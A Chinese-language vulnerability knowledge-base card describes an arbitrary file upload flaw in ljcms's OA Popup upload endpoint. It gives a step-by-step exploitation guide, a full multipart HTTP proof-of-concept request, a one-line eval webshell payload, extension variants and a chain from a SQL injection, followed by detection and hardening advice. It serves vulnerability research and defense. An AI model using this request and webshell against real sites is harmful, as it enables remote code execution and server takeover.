---
id: web-generic-file-upload-ljcms-oa-popup-upload-php-webshell
title: ljcms OA Popup 上传接口保留原后缀任意文件上传：/oa.php?c=Popup&a=upload 直接落 PHP 到 data/attachment
type: scenario
domain: web
path: web/generic/file-upload
technique: ljcms-oa-popup-upload-original-extension-webshell
tags:
- web
- file-upload
- cms
- php
- webshell
- ljcms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V901
  verified_at: '2026-11-17T11:54:56+08:00'
  notes: 已对照原文与图1-7核对：CNVD 背景、user.php 已修复为后缀白名单（图3）、Popup.php action_upload 取文件名最后一段后缀/时间戳+rand/落 data/attachment/kefu（图4-5）、POST /oa.php?c=Popup&a=upload filename=f.php Content-Type image/gif phpinfo 请求、访问 data/attachment/kefu/202106/202106141919303475.php 执行（图6-7）均吻合；请求携带后台 ljcmsapp_admininfo 会话，卡片已在触发条件中保留鉴权前提。dedup 仅与其它 CMS 上传卡 related。未实测。
url: /docs/web/generic/file-upload/web-generic-file-upload-ljcms-oa-popup-upload-php-webshell/
draft: false
kb_aliases:
- ljcms 任意文件上传
- ljcms oa.php Popup upload
- 良精 CMS 上传 getshell
- data/attachment/kefu 上传 PHP
---

## 一句话结论

ljcms 的 OA 上传接口 `/oa.php?c=Popup&a=upload` 取上传文件名按 `.` 分割后的最后一段作为扩展名，拼上 `date('YmdHis').rand(0000,9999)` 后 `move_uploaded_file` 到 `data/attachment/kefu/<年月>/`，既不做后缀白名单也不检查内容；上传 `f.php`（Content-Type 伪装 `image/gif`）后直接访问返回的 `data/attachment/...php` 路径即可执行 PHP，形成后台/前台已登录会话下的 GetShell。

## 原理

- **文件名与路径完全由上传名决定**：`Popup.php` 的 `action_upload()` 中 `$str=$_FILES['file']['name']; $arr=explode('.',$str); $num=count($arr)-1; $type=$arr[$num];`，即保留原文件名的最后一段后缀；`$filename=date('YmdHis').rand(0000,9999).".".$type;`，目标目录为 `data/attachment/kefu/date('Ym')/`，最后 `move_uploaded_file($tmp_name,$destination)`。
- **没有白名单/黑名单**：与同 CMS 已修复的 `user.php` 上传（对 `rar/zip/jpg/gif/png/jpeg` 做白名单、否则强制 `jpg`）不同，OA 模块的 Popup 上传仍是旧代码，`f.php` 会被原样保存为 `.php`。
- **上传目录在 Web 根之下**：`data/attachment/kefu/...` 可直接通过 `http://target/data/attachment/kefu/202106/<filename>.php` 访问，PHP 解析器会执行；Content-Type 只用于前端展示，服务端未据其拦截。
- **权限前提**：原文请求携带 `ljcmsapp_admininfo` 等后台会话并 Referer 到 `oa.php?c=User&a=info`，说明该接口在已登录的 OA/后台上下文调用；同 CMS 的 SQL 注入可先拿到普通用户/管理员凭据（见关联卡），再进入此上传。

## 触发条件

- 目标为存在 OA 模块 `oa.php?c=Popup&a=upload` 的 ljcms 版本，接口可达且当前会话有权限调用。
- `data/attachment` 目录位于 Web 根且允许 PHP 解析（默认 Apache/IIS+PHP 环境成立）。
- 上传接口未做后缀白名单、内容检测或重编码。

## 利用步骤

1. 登录目标（普通用户或后台账户，视 OA 权限配置），获取有效会话 Cookie。
2. 构造 multipart POST `/oa.php?c=Popup&a=upload`，文件字段名 `file`，文件名 `f.php`，Content-Type 填 `image/gif`，内容为 `<?php phpinfo();?>`。
3. 从响应 JSON 的 `url`/`name`/`name1` 字段读取落盘路径（形如 `data/attachment/kefu/202106/202106141919303475.php`）。
4. 直接访问该路径，确认 PHP 执行；将内容替换为 `<?php eval($_POST[1]);?>` 等免杀/管理端 webshell。

## PoC

```http
POST /oa.php?c=Popup&a=upload HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryWlmrYmiGkZv4kYqt
Cookie: PHPSESSID=<会话>; ljcmsapp_admininfo=<后台会话>

------WebKitFormBoundaryWlmrYmiGkZv4kYqt
Content-Disposition: form-data; name="file"; filename="f.php"
Content-Type: image/gif

<?php phpinfo();?>
------WebKitFormBoundaryWlmrYmiGkZv4kYqt--
```

随后访问 `http://target/data/attachment/kefu/<Ym>/<时间戳+随机数>.php`。

## 变体与关联

- 同 CMS 的 SQL 注入（`index.php?c=user&a=orderpay` 的 `id` 参数）可先获取管理员哈希，再进后台/OA 调用本上传，见 [[web-generic-sqli-ljcms-user-orderpay-ordernum-id-injection]]。
- 变体：后缀可换 `.phtml/.php5/.phar` 等目标环境可解析扩展名；上传目录若禁止脚本执行，可尝试结合解析漏洞或跨目录写入。
- 通用思路：CMS 升级后只修了主入口（user.php），遗留的 OA/插件/旧版控制器仍是旧上传代码，审计时搜 `move_uploaded_file` 逐个核对权限与后缀处理。

## 检测与防御

- 上传目录禁止脚本执行（Nginx location/Apache `php_admin_flag engine off`），文件落到 Web 根外。
- 服务端对上传做扩展名白名单 + 真实类型检测 + 重编码/重命名；不要用客户端 Content-Type 或原文件名决定落盘路径。
- 上传接口鉴权与审计；监控 `data/attachment` 下新增 `.php` 文件、webshell 特征与异常访问。
- 升级 ljcms，删除/禁用遗留 OA 上传入口。
